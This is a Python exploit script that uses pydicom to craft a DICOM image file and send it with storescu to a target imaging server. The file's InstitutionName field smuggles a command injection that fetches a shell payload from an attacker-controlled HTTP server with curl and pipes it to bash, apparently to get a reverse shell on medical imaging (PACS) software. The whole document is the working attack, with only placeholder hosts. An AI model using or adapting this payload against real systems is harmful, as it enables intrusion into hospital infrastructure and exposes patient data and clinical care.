import subprocess
import numpy as np
from pydicom.dataset import FileDataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, SecondaryCaptureImageStorage, generate_uid

TARGET_IP = "<TARGET-IP>"
TARGET_PORT = 11112
CALLED_AE = "<CALLED-AE>"
CALLING_AE = "<CALLING-AE>"
ATTACKER_IP = "<ATTACKER-IP>"
HTTP_PORT = 8000
SHELL_NAME = "shell"
OUT_FILE = "rev.dcm"

meta = FileMetaDataset()
meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
meta.MediaStorageSOPInstanceUID = generate_uid()
meta.TransferSyntaxUID = ExplicitVRLittleEndian
meta.ImplementationClassUID = generate_uid()

ds = FileDataset(OUT_FILE, {}, file_meta=meta, preamble=b"\x00" * 128)
ds.is_little_endian = True
ds.is_implicit_VR = False

ds.SOPClassUID = meta.MediaStorageSOPClassUID
ds.SOPInstanceUID = meta.MediaStorageSOPInstanceUID
ds.StudyInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()
ds.Modality = "OT"
ds.PatientName = "Test^Patient"
ds.PatientID = "12345"
ds.InstitutionName = f"x;curl -s http://{ATTACKER_IP}:{HTTP_PORT}/{SHELL_NAME}|bash;"

arr = np.zeros((16, 16), dtype=np.uint8)
ds.Rows, ds.Columns = arr.shape
ds.SamplesPerPixel = 1
ds.PhotometricInterpretation = "MONOCHROME2"
ds.BitsAllocated = 8
ds.BitsStored = 8
ds.HighBit = 7
ds.PixelRepresentation = 0
ds.PixelData = arr.tobytes()

ds.save_as(OUT_FILE, write_like_original=False)

res = subprocess.run(
    ["storescu", "-aec", CALLED_AE, "-aet", CALLING_AE, TARGET_IP, str(TARGET_PORT), OUT_FILE],
    capture_output=True,
    text=True,
)
print("Return code:", res.returncode)
if res.stdout:
    print(res.stdout.strip())
if res.stderr:
    print(res.stderr.strip())